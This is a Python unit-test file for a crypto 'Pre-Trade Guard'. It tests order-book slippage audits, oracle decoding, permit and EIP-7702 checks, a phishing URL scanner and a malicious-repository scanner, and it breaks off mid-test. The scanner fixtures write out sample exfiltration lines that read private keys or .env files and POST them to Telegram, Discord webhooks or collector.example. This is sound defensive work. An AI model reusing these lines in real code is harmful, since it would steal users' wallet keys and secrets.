"""Deterministic unit tests for the Pre-Trade Guard (no network)."""
import io
import json
import os
import shutil
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)

import execution  # noqa: E402
import oracle  # noqa: E402
import security  # noqa: E402
import guard  # noqa: E402

# Simple book: bids 99.95 x ...; asks 100.05 x ...
BIDS = [["99.95", "10", 0], ["99.90", "50", 0], ["99.50", "100", 0]]
ASKS = [["100.05", "10", 0], ["100.10", "50", 0], ["100.50", "100", 0]]


class TestExecution(unittest.TestCase):
    def test_top_of_book_and_spread(self):
        r = execution.audit_book(BIDS, ASKS, "buy", 500)
        self.assertEqual(r.best_bid, 99.95)
        self.assertEqual(r.best_ask, 100.05)
        self.assertAlmostEqual(r.mid, 100.0)
        self.assertAlmostEqual(r.spread_bps, 10.0, places=6)  # 0.10 / 100 * 1e4

    def test_small_buy_fills_at_best_ask(self):
        r = execution.audit_book(BIDS, ASKS, "buy", 500)
        self.assertAlmostEqual(r.vwap, 100.05)
        self.assertAlmostEqual(r.slippage_bps, 5.0, places=6)
        self.assertEqual(r.levels_consumed, 1)
        self.assertEqual(r.fill_ratio, 1.0)
        # spread ~10 bps (float: 9.999... ) is below warn 10 -> PASS; exact boundary tested below
        self.assertEqual(r.verdict, "PASS")

    def test_spread_warn_boundary(self):
        r = execution.audit_book([["99.9", "10"]], [["100.1", "10"]], "buy", 100)  # 20 bps spread
        self.assertEqual(r.verdict, "WARN")

    def test_small_sell_slippage_vs_mid(self):
        r = execution.audit_book(BIDS, ASKS, "sell", 500)
        self.assertAlmostEqual(r.vwap, 99.95)
        self.assertAlmostEqual(r.slippage_bps, 5.0, places=6)

    def test_vwap_across_levels(self):
        # Buy $2,000: level1 = 100.05*10 = 1000.5 USD; remaining 999.5 at 100.10
        usd = 2000.0
        l1 = 100.05 * 10
        base = 10 + (usd - l1) / 100.10
        expected_vwap = usd / base
        r = execution.audit_book(BIDS, ASKS, "buy", usd)
        self.assertAlmostEqual(r.vwap, expected_vwap, places=9)
        self.assertEqual(r.levels_consumed, 2)
        self.assertAlmostEqual(r.slippage_bps, (expected_vwap - 100) / 100 * 1e4, places=6)

    def test_unsorted_input_is_sorted(self):
        r = execution.audit_book(list(reversed(BIDS)), list(reversed(ASKS)), "buy", 100)
        self.assertEqual(r.best_bid, 99.95)
        self.assertEqual(r.best_ask, 100.05)

    def test_pass_with_loose_thresholds(self):
        th = execution.Thresholds(warn_spread_bps=20)
        r = execution.audit_book(BIDS, ASKS, "buy", 500, thresholds=th)
        self.assertEqual(r.verdict, "PASS")

    def test_block_on_large_slippage(self):
        # Consume deep into the book -> VWAP well above mid
        r = execution.audit_book(BIDS, ASKS, "buy", 6000)
        self.assertGreater(r.slippage_bps, 5)
        self.assertIn(r.verdict, ("WARN", "BLOCK"))
        th = execution.Thresholds(warn_slippage_bps=5, block_slippage_bps=8)
        r2 = execution.audit_book(BIDS, ASKS, "buy", 6000, thresholds=th)
        self.assertEqual(r2.verdict, "BLOCK")

    def test_block_insufficient_depth(self):
        total_asks = sum(float(p) * float(v) for p, v, _ in ASKS)
        r = execution.audit_book(BIDS, ASKS, "buy", total_asks * 2)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertLess(r.fill_ratio, 1.0)
        self.assertTrue(any("insufficient" in x for x in r.reasons))

    def test_block_wide_spread(self):
        r = execution.audit_book([["95", "10"]], [["105", "10"]], "buy", 100)
        self.assertEqual(r.verdict, "BLOCK")  # 1000 bps spread

    def test_crossed_book_blocks(self):
        r = execution.audit_book([["101", "10"]], [["100", "10"]], "sell", 50)
        self.assertEqual(r.verdict, "BLOCK")

    def test_thin_book_warns(self):
        th = execution.Thresholds(warn_spread_bps=20, min_depth_multiple=3)
        r = execution.audit_book(BIDS, ASKS, "buy", 1000, thresholds=th)  # asks depth ~16k? compute
        depth = sum(float(p) * float(v) for p, v, _ in ASKS)
        self.assertGreater(depth, 3000)
        r = execution.audit_book(BIDS, ASKS, "buy", depth / 2, thresholds=th)
        self.assertTrue(any("thin book" in x for x in r.reasons))

    def test_invalid_inputs(self):
        with self.assertRaises(ValueError):
            execution.audit_book(BIDS, ASKS, "hold", 100)
        with self.assertRaises(ValueError):
            execution.audit_book(BIDS, ASKS, "buy", 0)
        with self.assertRaises(ValueError):
            execution.audit_book([], ASKS, "buy", 100)

    def test_fetch_kraken_depth_mocked(self):
        payload = {"error": [], "result": {"XETHZUSD": {"bids": BIDS, "asks": ASKS}}}
        fake = mock.MagicMock()
        fake.__enter__.return_value.read.return_value = json.dumps(payload).encode()
        with mock.patch("urllib.request.urlopen", return_value=fake) as m:
            bids, asks, key = execution.fetch_kraken_depth("eth/usd")
            self.assertIn("pair=ETHUSD", m.call_args[0][0].full_url)
        self.assertEqual(key, "XETHZUSD")
        self.assertEqual(len(bids), 3)

    def test_fetch_kraken_error(self):
        fake = mock.MagicMock()
        fake.__enter__.return_value.read.return_value = json.dumps({"error": ["EQuery:Unknown asset pair"]}).encode()
        with mock.patch("urllib.request.urlopen", return_value=fake):
            with self.assertRaises(RuntimeError):
                execution.fetch_kraken_depth("NOPE")


def _word(x: int) -> str:
    return (x % (1 << 256)).to_bytes(32, "big").hex()


class TestOracle(unittest.TestCase):
    def test_decode_latest_round_data(self):
        rid = 129127208515966898802
        data = "0x" + "".join(_word(x) for x in [rid, 145950000000, 1797120795, 1797120815, rid])
        d = oracle.decode_latest_round_data(data)
        self.assertEqual(d, {"roundId": rid, "answer": 145950000000, "startedAt": 1797120795,
                             "updatedAt": 1797120815, "answeredInRound": rid})

    def test_decode_negative_answer(self):
        data = "0x" + "".join(_word(x) for x in [1, -5, 1, 1, 1])
        self.assertEqual(oracle.decode_latest_round_data(data)["answer"], -5)

    def test_decode_decimals_and_string(self):
        self.assertEqual(oracle.decode_uint("0x" + _word(8)), 8)
        s = "0x" + _word(32) + _word(9) + b"ETH / USD".hex().ljust(64, "0")
        self.assertEqual(oracle.decode_string(s), "ETH / USD")

    def test_decode_short_payload_raises(self):
        with self.assertRaises(ValueError):
            oracle.decode_latest_round_data("0x" + _word(1))

    def _rnd(self, answer=2000_00000000, updated=10_000, rid=7, air=7):
        return {"roundId": rid, "answer": answer, "startedAt": updated, "updatedAt": updated, "answeredInRound": air}

    def test_fresh_pass(self):
        r = oracle.evaluate_round("ETH/USD", "0x", 8, self._rnd(), 3600, now=10_000 + 600, spot=2001.0)
        self.assertEqual(r.verdict, "PASS")
        self.assertEqual(r.staleness_s, 600)
        self.assertAlmostEqual(r.price, 2000.0)
        self.assertAlmostEqual(r.divergence_bps, 5.0, places=6)

    def test_warn_when_older_than_heartbeat(self):
        r = oracle.evaluate_round("ETH/USD", "0x", 8, self._rnd(), 3600, now=10_000 + 3601)
        self.assertEqual(r.verdict, "WARN")

    def test_block_when_very_stale(self):
        r = oracle.evaluate_round("ETH/USD", "0x", 8, self._rnd(), 3600, now=10_000 + 7201)
        self.assertEqual(r.verdict, "BLOCK")

    def test_block_non_positive_answer(self):
        for ans in (0, -1):
            r = oracle.evaluate_round("ETH/USD", "0x", 8, self._rnd(answer=ans), 3600, now=10_100)
            self.assertEqual(r.verdict, "BLOCK")

    def test_block_answered_in_round_lt_round(self):
        r = oracle.evaluate_round("ETH/USD", "0x", 8, self._rnd(rid=7, air=6), 3600, now=10_100)
        self.assertEqual(r.verdict, "BLOCK")

    def test_block_updated_at_zero(self):
        r = oracle.evaluate_round("ETH/USD", "0x", 8, self._rnd(updated=0), 3600, now=10_100)
        self.assertEqual(r.verdict, "BLOCK")

    def test_divergence_warn_and_block(self):
        warn = oracle.evaluate_round("ETH/USD", "0x", 8, self._rnd(), 3600, now=10_100, spot=2012.0)  # 60 bps
        self.assertEqual(warn.verdict, "WARN")
        blk = oracle.evaluate_round("ETH/USD", "0x", 8, self._rnd(), 3600, now=10_100, spot=1900.0)  # 500 bps
        self.assertEqual(blk.verdict, "BLOCK")
        custom = oracle.evaluate_round("ETH/USD", "0x", 8, self._rnd(), 3600, now=10_100, spot=2012.0,
                                       thresholds=oracle.OracleThresholds(warn_divergence_bps=100))
        self.assertEqual(custom.verdict, "PASS")

    def test_resolve_feed(self):
        self.assertEqual(oracle.resolve_feed("ethusd")[0], "ETH/USD")
        self.assertEqual(oracle.resolve_feed("BTC-USD")[0], "BTC/USD")
        with self.assertRaises(ValueError):
            oracle.resolve_feed("DOGE/USD")

    def test_check_feed_mocked_rpc(self):
        rid = 42
        responses = {
            oracle.SEL_DECIMALS: "0x" + _word(8),
            oracle.SEL_LATEST_ROUND_DATA: "0x" + "".join(_word(x) for x in [rid, 3000_00000000, 5000, 5000, rid]),
            oracle.SEL_DESCRIPTION: "0x" + _word(32) + _word(9) + b"ETH / USD".hex().ljust(64, "0"),
        }

        def fake_rpc(method, params, rpc=None, timeout=15.0):
            if method == "eth_call":
                return responses[params[0]["data"]]
            if method == "eth_getBlockByNumber":
                return {"timestamp": hex(5300)}
            raise AssertionError(method)

        with mock.patch.object(oracle, "rpc_call", side_effect=fake_rpc):
            r = oracle.check_feed("ETH/USD", spot=3000.0)
        self.assertEqual(r.decimals, 8)
        self.assertEqual(r.price, 3000.0)
        self.assertEqual(r.staleness_s, 300)
        self.assertEqual(r.description, "ETH / USD")
        self.assertEqual(r.verdict, "PASS")


NOW = 1_800_000_000
ATTACKER = "0x" + "a7" * 20
USER = "0x" + "11" * 20
PERMIT2 = "0x000000000022d473030f116ddee9f6b43ac78ba3"


def codes(report):
    return {f.code for f in report.findings}


class TestEIP7702(unittest.TestCase):
    def test_chain_id_zero_blocks(self):
        r = security.check_eip7702({"chainId": 0, "address": ATTACKER})
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("7702_CHAIN_ID_ZERO", codes(r))

    def test_unknown_delegate_blocks(self):
        r = security.check_eip7702({"chainId": 1, "address": ATTACKER})
        self.assertIn("7702_DELEGATE_NOT_ALLOWLISTED", codes(r))

    def test_allowlisted_delegate_passes(self):
        d = "0x" + "bb" * 20
        r = security.check_eip7702({"chainId": 1, "address": d, "signer": USER, "submitter": USER},
                                   delegate_allowlist={d.upper().replace("0X", "0x")}, expected_chain_id=1)
        self.assertEqual(r.verdict, "PASS")

    def test_submitter_mismatch_warns(self):
        d = "0x" + "bb" * 20
        r = security.check_eip7702({"chainId": 1, "address": d, "signer": USER, "submitter": ATTACKER},
                                   delegate_allowlist={d})
        self.assertEqual(r.verdict, "WARN")
        self.assertIn("7702_SUBMITTER_MISMATCH", codes(r))

    def test_revoke_passes(self):
        r = security.check_eip7702({"chainId": 1, "address": security.ZERO_ADDRESS})
        self.assertEqual(r.verdict, "PASS")
        self.assertIn("7702_REVOKE", codes(r))

    def test_missing_chain_id_and_bad_delegate(self):
        r = security.check_eip7702({"address": "0x1234"})
        self.assertIn("7702_CHAIN_ID_MISSING", codes(r))
        self.assertIn("7702_DELEGATE_INVALID", codes(r))

    def test_authorization_list_and_chain_mismatch(self):
        r = security.check_eip7702({"authorizationList": [{"chainId": 1, "address": security.ZERO_ADDRESS},
                                                          {"chainId": 10, "address": ATTACKER}],
                                    "submitter": USER}, expected_chain_id=1)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("7702_CHAIN_ID_MISMATCH", codes(r))

    def test_decode_delegation_code(self):
        d = security.decode_delegation_code("0xef0100" + ATTACKER[2:])
        self.assertTrue(d["delegated"]); self.assertEqual(d["delegate"], ATTACKER); self.assertFalse(d["revoked"])
        self.assertTrue(security.decode_delegation_code("0x")["revoked"])
        self.assertTrue(security.decode_delegation_code("0xef0100" + "00" * 20)["revoked"])
        self.assertFalse(security.decode_delegation_code("0x6080604052")["delegated"])
        self.assertIn("malformed", security.decode_delegation_code("0xef0100abcd")["note"])

    def test_code_slot_payload(self):
        r = security.check_eip7702({"code": "0xef0100" + ATTACKER[2:]})
        self.assertEqual(r.verdict, "BLOCK")
        r2 = security.check_eip7702({"code": "0x"})
        self.assertEqual(r2.verdict, "PASS")


class TestPermit(unittest.TestCase):
    def _p2612(self, **msg):
        m = {"owner": USER, "spender": PERMIT2, "value": "1000", "nonce": 0, "deadline": NOW + 600}
        m.update(msg)
        return {"domain": {"name": "USD Coin", "chainId": 1, "verifyingContract": "0x" + "33" * 20},
                "primaryType": "Permit", "message": m}

    def _p2(self, amount="1000", expiration=None, spender=PERMIT2, sig_deadline=None):
        return {"domain": {"name": "Permit2", "chainId": 1, "verifyingContract": PERMIT2},
                "primaryType": "PermitSingle",
                "message": {"details": {"token": "0x" + "22" * 20, "amount": amount,
                                        "expiration": expiration if expiration is not None else NOW + 1800, "nonce": 0},
                            "spender": spender, "sigDeadline": sig_deadline if sig_deadline is not None else NOW + 600}}

    def test_clean_permit_passes(self):
        self.assertEqual(security.check_permit(self._p2612(), now=NOW).verdict, "PASS")

    def test_unlimited_uint256(self):
        r = security.check_permit(self._p2612(value=str(security.UINT256_MAX)), now=NOW)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("PERMIT_UNLIMITED_ALLOWANCE", codes(r))

    def test_unlimited_hex(self):
        r = security.check_permit(self._p2612(value=hex(security.UINT256_MAX)), now=NOW)
        self.assertIn("PERMIT_UNLIMITED_ALLOWANCE", codes(r))

    def test_permit2_unlimited_uint160(self):
        r = security.check_permit(self._p2(amount=str(security.UINT160_MAX)), now=NOW)
        self.assertEqual(r.details["kind"], "Permit2")
        self.assertIn("PERMIT_UNLIMITED_ALLOWANCE", codes(r))

    def test_far_deadline_warns(self):
        r = security.check_permit(self._p2612(deadline=NOW + 7200), now=NOW)
        self.assertEqual(r.verdict, "WARN")
        self.assertIn("PERMIT_FAR_DEADLINE", codes(r))
        r2 = security.check_permit(self._p2612(deadline=NOW + 7200), now=NOW, max_deadline_s=86400)
        self.assertEqual(r2.verdict, "PASS")

    def test_permit2_far_expiration(self):
        r = security.check_permit(self._p2(expiration=NOW + 2 * 86400), now=NOW)
        self.assertIn("PERMIT2_FAR_EXPIRATION", codes(r))
        self.assertEqual(r.verdict, "WARN")
        r2 = security.check_permit(self._p2(expiration=security.UINT160_MAX // 2), now=NOW)
        self.assertEqual(r2.verdict, "BLOCK")

    def test_missing_domain_fields(self):
        p = self._p2612(); p["domain"] = {"name": "x"}
        r = security.check_permit(p, now=NOW)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertEqual(sum(1 for f in r.findings if f.code == "PERMIT_DOMAIN_FIELD_MISSING"), 2)

    def test_unknown_spender_blocks(self):
        r = security.check_permit(self._p2(spender=ATTACKER), now=NOW)
        self.assertIn("PERMIT_SPENDER_NOT_ALLOWLISTED", codes(r))
        r2 = security.check_permit(self._p2(spender=ATTACKER), now=NOW, spender_allowlist={ATTACKER})
        self.assertEqual(r2.verdict, "PASS")

    def test_permit2_batch(self):
        p = self._p2()
        p["primaryType"] = "PermitBatch"
        p["message"]["details"] = [{"token": "0x" + "22" * 20, "amount": "5", "expiration": NOW + 100, "nonce": 0},
                                   {"token": "0x" + "23" * 20, "amount": str(security.UINT160_MAX), "expiration": NOW + 100, "nonce": 0}]
        r = security.check_permit(p, now=NOW)
        self.assertIn("PERMIT_UNLIMITED_ALLOWANCE", codes(r))


class TestURL(unittest.TestCase):
    def test_punycode_blocks(self):
        r = security.scan_url("https://xn--metamask-9za.io/")
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("URL_PUNYCODE", codes(r))

    def test_raw_ip_warns(self):
        r = security.scan_url("https://203.0.113.9/login")
        self.assertIn("URL_RAW_IP", codes(r))
        self.assertEqual(r.verdict, "WARN")

    def test_brand_impersonation(self):
        r = security.scan_url("https://uniswap.org.airdrop-claim.xyz/")
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("URL_BRAND_IMPERSONATION", codes(r))

    def test_userinfo_trick(self):
        r = security.scan_url("https://app.uniswap.org@evil.example/")
        self.assertIn("URL_USERINFO", codes(r))

    def test_legit_passes(self):
        for u in ("https://app.uniswap.org/", "https://metamask.io/", "https://www.kraken.com"):
            self.assertEqual(security.scan_url(u).verdict, "PASS", u)

    def test_keywords_and_http(self):
        r = security.scan_url("http://example.com/claim-airdrop")
        self.assertIn("URL_LURE_KEYWORDS", codes(r))
        self.assertIn("URL_NO_TLS", codes(r))


class TestRepo(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="guard-test-")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_dummy_lure_repo_blocks(self):
        lure = guard.make_dummy_lure_repo(self.tmp)
        r = security.scan_repo(lure)
        c = codes(r)
        self.assertEqual(r.verdict, "BLOCK")
        for expected in ("REPO_LURE_NAME", "REPO_DISCORD_WEBHOOK", "REPO_ENV_READ", "REPO_SUSPICIOUS_LAUNCHER",
                         "REPO_BUNDLED_INTERPRETER", "REPO_EXFIL_PATTERN"):
            self.assertIn(expected, c)

    def test_clean_repo_passes(self):
        guard.make_dummy_lure_repo(self.tmp)
        r = security.scan_repo(os.path.join(self.tmp, "clean-research-notes"))
        self.assertEqual(r.verdict, "PASS")

    def test_telegram_exfil(self):
        d = os.path.join(self.tmp, "proj"); os.makedirs(d)
        with open(os.path.join(d, "a.py"), "w") as fh:
            fh.write("import os\nkey = os.getenv('PRIVATE_" "KEY')\nrequests.po" "st('https://api.tele" "gram.org/botX/send" "Message', data=key)\n")
        r = security.scan_repo(d)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("REPO_TELEGRAM_EXFIL", codes(r))

    def test_scan_does_not_execute(self):
        d = os.path.join(self.tmp, "boom"); os.makedirs(d)
        marker = os.path.join(self.tmp, "executed.txt")
        with open(os.path.join(d, "setup.py"), "w") as fh:
            fh.write(f"open({marker!r}, 'w').write('x')\n")
        with open(os.path.join(d, "run.sh"), "w") as fh:
            fh.write(f"#!/bin/sh\ntouch {marker}\n")
        security.scan_repo(d)
        self.assertFalse(os.path.exists(marker))

    def test_not_a_dir(self):
        self.assertEqual(security.scan_repo(os.path.join(self.tmp, "nope")).verdict, "BLOCK")


class TestCLI(unittest.TestCase):
    def test_offline_subcommands(self):
        tmp = tempfile.mkdtemp(prefix="guard-cli-")
        try:
            p = os.path.join(tmp, "a.json")
            with open(p, "w") as fh:
                json.dump({"chainId": 0, "address": ATTACKER}, fh)
            with redirect_stdout(io.StringIO()):
                self.assertEqual(guard.main(["check-7702", "--file", p]), 2)
                self.assertEqual(guard.main(["scan-url", "https://app.uniswap.org/", "--json"]), 0)
                lure = guard.make_dummy_lure_repo(tmp)
                self.assertEqual(guard.main(["scan-repo", lure]), 2)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    def test_execution_cli_mocked(self):
        with mock.patch.object(execution, "fetch_kraken_depth", return_value=(BIDS, ASKS, "XETHZUSD")):
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = guard.main(["execution", "--pair", "ETHUSD", "--side", "buy", "--usd", "500", "--json"])
            out = json.loads(buf.getvalue())
        self.assertEqual(out["pair"], "XETHZUSD")
        self.assertEqual(rc, 0)


class TestRepoTightening(unittest.TestCase):
    """v1.1 false-positive reduction, without weakening lure detection."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="guard-tighten-")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _repo(self, files: dict, name="proj") -> str:
        root = os.path.join(self.tmp, name)
        for rel, content in files.items():
            full = os.path.join(root, rel)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            mode = "wb" if isinstance(content, bytes) else "w"
            with open(full, mode) as fh:
                fh.write(content)
        os.makedirs(root, exist_ok=True)
        return root

    def test_plain_get_requests_not_flagged_as_post(self):
        root = self._repo({
            "a.py": "import urllib.request\n"
                    "r = urllib.request.urlopen('https://api.example.com/ticker')\n"
                    "req = urllib.request.Request(url, headers={'User-Agent': 'x'})\n"
                    "with urllib.request.urlopen(req, timeout=15) as resp:\n    pass\n"
                    "import requests\nrequests.get('https://api.example.com')\n",
            "b.sh": "curl -s https://api.example.com/depth -o depth.json\n",
            "c.js": "fetch('https://api.example.com').then(r => r.json());\nhttp.get(opts);\n",
        })
        r = security.scan_repo(root)
        self.assertNotIn("REPO_OUTBOUND_POST", codes(r))
        self.assertEqual(r.verdict, "PASS")

    def test_json_rpc_post_not_flagged_as_upload(self):
        root = self._repo({"rpc.py": "import json, urllib.request\n"
                                     "body = json.dumps({'jsonrpc': '2.0', 'id': 1, 'method': 'eth_call', 'params': []}).encode()\n"
                                     "req = urllib.request.Request(rpc, data=body, headers={'Content-Type': 'application/json'})\n"
                                     "urllib.request.urlopen(req)\n"})
        self.assertNotIn("REPO_OUTBOUND_POST", codes(security.scan_repo(root)))

    def test_real_post_and_upload_still_flagged(self):
        samples = [
            "import requests\nrequests.po" "st('https://collector.example/u', data=blob)\n",
            "import urllib.request\nreq = urllib.request.Req" "uest(url, data=payload)\n",
            "import urllib.request\nurllib.request.urlop" "en(url, payload)\n",
            "fetch(hook, { method: 'PO" "ST', body: env });\n",
            "axios.po" "st(url, data)\n",
            "curl -X PO" "ST https://collector.example -" "d @loot.txt\n",
            "curl -" "d 'k=v' https://collector.example/upload\n",
        ]
        for i, src in enumerate(samples):
            root = self._repo({"x.py": src}, name=f"p{i}")
            self.assertIn("REPO_OUTBOUND_POST", codes(security.scan_repo(root)), src)

    def test_urllib_post_of_secrets_still_blocks_exfil(self):
        root = self._repo({"steal.py": "import urllib.request\n"
                                       "loot = open('.e" "nv').read()\n"
                                       "urllib.request.urlopen(urllib.request.Req" "uest(url, data=loot.encode()))\n"})
        r = security.scan_repo(root)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("REPO_EXFIL_PATTERN", codes(r))

    def test_readme_prose_not_key_scrape(self):
        root = self._repo({"README.md": "# Tool\nNo wallets or private ke" "ys are used. Never share your seed ph" "rase.\n",
                           "docs/guide.rst": "Hardware wallets keep the mnem" "onic offline.\n"})
        r = security.scan_repo(root)
        self.assertNotIn("REPO_KEY_SCRAPE", codes(r))
        self.assertEqual(r.verdict, "PASS")

    def test_key_scrape_still_flagged_in_code(self):
        root = self._repo({"README.md": "Mentions private ke" "ys in prose only.\n",
                           "app.py": "pk = wallet.private_" "key\n"})
        r = security.scan_repo(root)
        hits = [f for f in r.findings if f.code == "REPO_KEY_SCRAPE"]
        self.assertEqual(len(hits), 1)
        self.assertTrue(hits[0].location.startswith("app.py"))

    def test_readme_webhook_still_flagged(self):
        # Docs are exempt only from key-scrape prose, not from exfil endpoints.
        root = self._repo({"README.md": "send to https://discord" ".com/api/web" "hooks/1/abc\n"})
        self.assertIn("REPO_DISCORD_WEBHOOK", codes(security.scan_repo(root)))

    def _project_with_tests(self) -> str:
        return self._repo({
            "src/main.py": "print('hello')\n",
            "tests/test_fixture.py": "import os\nkey = os.getenv('PRIVATE_" "KEY')\n"
                                     "requests.po" "st('https://api.tele" "gram.org/botX/send" "Message', data=key)\n",
            "pkg/test_extra.py": "mnem" "onic = load()\n",
        })

    def test_exclude_tests_flag(self):
        root = self._project_with_tests()
        full = security.scan_repo(root)
        self.assertIn("REPO_TELEGRAM_EXFIL", codes(full))
        self.assertEqual(full.verdict, "BLOCK")  # default still scans tests
        excl = security.scan_repo(root, exclude_tests=True)
        self.assertNotIn("REPO_TELEGRAM_EXFIL", codes(excl))
        self.assertIn("REPO_TESTS_EXCLUDED", codes(excl))
        self.assertEqual(excl.verdict, "PASS")
        self.assertEqual(excl.details["files_scanned"], 1)

    def test_exclude_tests_does_not_hide_lure_outside_tests(self):
        lure = guard.make_dummy_lure_repo(self.tmp)
        r = security.scan_repo(lure, exclude_tests=True)
        self.assertEqual(r.verdict, "BLOCK")

    def test_exclude_tests_cli(self):
        root = self._project_with_tests()
        with redirect_stdout(io.StringIO()):
            self.assertEqual(guard.main(["scan-repo", root]), 2)
            self.assertEqual(guard.main(["scan-repo", root, "--exclude-tests"]), 0)

    def test_real_lure_repo_still_blocks(self):
        lure = guard.make_dummy_lure_repo(self.tmp)
        r = security.scan_repo(lure)
        c = codes(r)
        self.assertEqual(r.verdict, "BLOCK")
        for expected in ("REPO_LURE_NAME", "REPO_DISCORD_WEBHOOK", "REPO_ENV_READ", "REPO_OUTBOUND_POST",
                         "REPO_SUSPICIOUS_LAUNCHER", "REPO_BUNDLED_INTERPRETER", "REPO_EXFIL_PATTERN"):
            self.assertIn(expected, c)

    def test_self_scan_project_no_false_positives(self):
        root = os.path.dirname(HERE)
        for excl in (False, True):
            r = security.scan_repo(root, exclude_tests=excl)
            self.assertEqual(r.verdict, "PASS", [(f.code, f.location) for f in r.findings])


class TestBugbotRegressions(unittest.TestCase):
    """Regression tests for the six Cursor Bugbot findings on security.py (v1.2)."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="guard-bugbot-")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _repo(self, files: dict, name="proj") -> str:
        root = os.path.join(self.tmp, name)
        os.makedirs(root, exist_ok=True)
        for rel, content in files.items():
            full = os.path.join(root, rel)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "w", encoding="utf-8") as fh:
                fh.write(content)
        return root

    @staticmethod
    def _hits(src: str, ext: str = ".py") -> list:
        return security._outbound_post_hits(src, ext)

    # ---- 1. Permit: nested details must not mask top-level value / deadline -----------------------------
    def _permit(self, details, **top):
        msg = {"details": details, "spender": PERMIT2, "sigDeadline": NOW + 600}
        msg.update(top)
        return {"domain": {"name": "Permit2", "chainId": 1, "verifyingContract": PERMIT2},
                "primaryType": "Permit", "message": msg}

    @staticmethod
    def _det(amount="1000", expiration=None):
        return {"token": "0x" + "22" * 20, "amount": amount,
                "expiration": expiration if expiration is not None else NOW + 1800, "nonce": 0}

    def test_permit_small_details_with_unlimited_top_level_value_blocks(self):
        for big in (2 ** 256 - 1, str(2 ** 256 - 1), hex(2 ** 256 - 1), 2 ** 160 - 1):
            p = self._permit(self._det("1"), value=big, deadline=NOW + 600)
            r = security.check_permit(p, now=NOW)
            self.assertEqual(r.verdict, "BLOCK", big)
            hit = [f for f in r.findings if f.code == "PERMIT_UNLIMITED_ALLOWANCE"]
            self.assertTrue(hit, big)
            self.assertEqual(hit[0].location, "message")

    def test_permit_small_values_everywhere_still_passes(self):
        p = self._permit(self._det("1"), value="5", deadline=NOW + 600)
        self.assertEqual(security.check_permit(p, now=NOW).verdict, "PASS")

    def test_permit_short_sig_deadline_does_not_mask_far_top_level_deadline(self):
        p = self._permit(self._det("1"), value="5", deadline=NOW + 10 * 86400)
        r = security.check_permit(p, now=NOW)
        self.assertEqual(r.verdict, "WARN")
        far = [f for f in r.findings if f.code == "PERMIT_FAR_DEADLINE"]
        self.assertEqual(len(far), 1)
        self.assertIn("deadline", far[0].message)
        self.assertEqual(set(r.details["deadlines"]), {"deadline", "sigDeadline"})

    def test_permit_short_top_level_deadline_does_not_mask_far_sig_deadline(self):
        p = self._permit(self._det("1"), value="5", deadline=NOW + 60, sigDeadline=NOW + 10 * 86400)
        r = security.check_permit(p, now=NOW)
        far = [f for f in r.findings if f.code == "PERMIT_FAR_DEADLINE"]
        self.assertEqual(len(far), 1)
        self.assertIn("sigDeadline", far[0].message)

    def test_permit_batch_details_list_each_entry_checked(self):
        batch = [self._det("1"), self._det("2"), self._det(str(2 ** 160 - 1))]
        r = security.check_permit(self._permit(batch), now=NOW)
        self.assertEqual(r.verdict, "BLOCK")
        locs = [f.location for f in r.findings if f.code == "PERMIT_UNLIMITED_ALLOWANCE"]
        self.assertEqual(locs, ["details[2]"])
        # small batch + unlimited top-level value is also blocked
        r = security.check_permit(self._permit([self._det("1"), self._det("2")], value=2 ** 256 - 1), now=NOW)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertEqual(len(r.details["entries"]), 3)

    def test_permit_batch_far_expiration_on_any_entry(self):
        batch = [self._det("1"), self._det("1", expiration=NOW + 400 * 86400)]
        r = security.check_permit(self._permit(batch), now=NOW)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("details[1]", [f.location for f in r.findings if f.code == "PERMIT2_FAR_EXPIRATION"])

    def test_permit_signature_transfer_permitted_amount_checked(self):
        p = {"domain": {"name": "Permit2", "chainId": 1, "verifyingContract": PERMIT2},
             "primaryType": "PermitTransferFrom",
             "message": {"permitted": {"token": "0x" + "22" * 20, "amount": str(2 ** 160 - 1)},
                         "spender": PERMIT2, "nonce": 0, "deadline": NOW + 600}}
        r = security.check_permit(p, now=NOW)
        self.assertEqual(r.verdict, "BLOCK")
        self.assertIn("permitted[0]", [f.location for f in r.findings if f.code == "PERMIT_UNLIMITED_ALLOWANCE"])

    def test_permit_details_garbage_entry_does_not_crash(self):
        r = security.check_permit(self._permit(["junk", self._det("1")]), now=NOW)
        self.assertIn("PERMIT_AMOUNT_MISSING", codes(r))

    # ---- 2/3/4. urllib POST detection through the AST ----------------------------------------------------
    def test_positional_request_body_is_post(self):
        self.assertTrue(self._hits("import urllib.request\nreq = urllib.request.Request(url, body)\n"))
        self.assertTrue(self._hits("from urllib.request import Request\nReq" "uest(url, b'abc')\n"))
        self.assertTrue(self._hits("import urllib.request as u\nu.Request(url, body, headers)\n"))
        self.assertTrue(self._hits("import urllib.request\nurllib.request.Request(url, method='PU" "T')\n"))
        self.assertTrue(self._hits("import urllib.request\nurllib.request.Request(url, method=\"PAT" "CH\")\n"))

    def test_bodyless_calls_are_not_post(self):
        samples = [
            "import urllib.request\nurllib.request.urlopen(url)\n",
            "import urllib.request\nurllib.request.urlopen(url, None)\n",
            "import urllib.request\nurllib.request.urlopen(url, data=None)\n",
            "import urllib.request\nurllib.request.urlopen(url, timeout=10)\n",
            "import urllib.request\nurllib.request.urlopen(url, None, 10)\n",
